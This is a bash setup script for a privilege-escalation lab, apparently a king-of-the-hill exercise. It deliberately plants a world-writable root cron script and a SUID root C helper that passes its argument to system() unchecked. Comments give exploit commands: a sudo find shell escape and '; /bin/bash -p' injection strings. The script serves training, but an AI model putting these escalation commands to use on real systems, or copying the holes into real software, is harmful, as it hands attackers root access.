#!/usr/bin/env bash
set -euo pipefail

mkdir -p /opt/lab

# ── Path 1: sudo NOPASSWD find (most obvious) ────────────────────────────────
# Hint visible in sudo -l output.
# Exploit: sudo find . -exec /bin/bash \; -quit

# ── Path 2: world-writable cron script ───────────────────────────────────────
# /etc/cron.d/lab-backup runs /opt/lab/backup.sh as root every minute.
# backup.sh is chmod 777 — inject a reverse shell or copy bash with SUID.
cat > /opt/lab/backup.sh <<'SCRIPT'
#!/bin/bash
# System backup — runs as root via cron (do not modify)
tar czf /tmp/backup-$(date +%Y%m%d).tar.gz /var/log 2>/dev/null || true
SCRIPT
chmod 777 /opt/lab/backup.sh
echo "* * * * * root /opt/lab/backup.sh 2>/dev/null" > /etc/cron.d/lab-backup

# ── Path 3: SUID binary with command injection ───────────────────────────────
# /opt/lab/helper is SUID root and passes its argument directly to system()
# via: snprintf(cmd, sizeof(cmd), "tail -n 5 %s", argv[1])
# Exploit: /opt/lab/helper "; /bin/bash -p"
#       or: /opt/lab/helper "; chmod +s /bin/bash"
cat > /tmp/_helper.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main(int argc, char *argv[]) {
    if (argc < 2) { printf("Usage: helper <logfile>\n"); return 1; }
    setuid(0); setgid(0);
    char cmd[512];
    snprintf(cmd, sizeof(cmd), "tail -n 5 %s", argv[1]);
    return system(cmd);
}
EOF
gcc -o /opt/lab/helper /tmp/_helper.c
chown root:root /opt/lab/helper
chmod 4755 /opt/lab/helper
rm /tmp/_helper.c

# ── King file ─────────────────────────────────────────────────────────────────
echo "nobody" > /root/king.txt
chmod 644 /root/king.txt
